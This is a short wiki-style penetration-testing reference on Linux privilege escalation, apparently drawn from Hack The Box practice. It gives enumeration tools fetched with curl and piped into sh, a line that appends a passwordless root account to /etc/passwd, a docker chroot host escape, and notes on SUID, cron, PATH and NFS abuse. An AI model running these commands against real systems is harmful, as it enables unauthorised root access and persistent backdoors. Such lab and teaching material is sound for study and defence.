# Technique: Linux Privilege Escalation

> Category: PrivEsc | Tags: sudo, suid, cron, capabilities, lpe
> Source: Community knowledge, HTB experience

---

## Automated Enumeration (Run First)

```bash
# LinPEAS — comprehensive
curl -s https://linpeas.sh | sh 2>/dev/null | tee /tmp/lpe.txt

# LinEnum
wget -q https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh -O /tmp/linenum.sh
chmod +x /tmp/linenum.sh && /tmp/linenum.sh | tee /tmp/linenum.txt

# LSE (Linux Smart Enumeration)
curl -s https://github.com/diego-treitos/linux-smart-enumeration/releases/latest/download/lse.sh | sh -s -- -l 1
```

---

## Manual Checklist

### 1. Sudo Rights
```bash
sudo -l
# Look for: NOPASSWD entries, LD_PRELOAD, env_keep
# GTFOBins: https://gtfobins.github.io/
```

### 2. SUID Binaries
```bash
find / -perm -4000 -type f 2>/dev/null
# Check against GTFOBins for each result
```

### 3. Writable Cron Jobs
```bash
cat /etc/crontab
ls -la /etc/cron.d/
ls -la /var/spool/cron/crontabs/
# Look for world-writable scripts called by cron
```

### 4. Capabilities
```bash
getcap -r / 2>/dev/null
# Dangerous caps: cap_setuid, cap_net_raw, cap_dac_override
```

### 5. Writable /etc/passwd
```bash
ls -la /etc/passwd
# If writable: add root user
echo 'pwned::0:0:root:/root:/bin/bash' >> /etc/passwd
su pwned
```

### 6. Kernel Exploits
```bash
uname -a
# Check exploit-db / searchsploit for kernel version
searchsploit linux kernel $(uname -r)
```

### 7. PATH Hijacking
```bash
echo $PATH
# If . is in PATH or has writable dirs before system dirs:
# Place malicious binary named same as called binary
```

### 8. Docker/LXC Escape
```bash
id  # check for docker group
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

### 9. NFS No_root_squash
```bash
cat /etc/exports
# If no_root_squash → mount NFS share as local root, drop SUID binary
```

### 10. Writable Service Files
```bash
find /etc/systemd/system /lib/systemd/system -writable 2>/dev/null
# Modify ExecStart, restart service
```

---

## Quick Wins (Try These First)

1. `sudo -l` → GTFOBins
2. SUID on `find`, `vim`, `python`, `bash`, `cp`
3. World-writable cron script
4. `/etc/passwd` writable
5. Docker group membership

---

## Related Pages

- [[port-scanning]] — initial access prerequisite
- [[web-enum]] — often leads to initial foothold
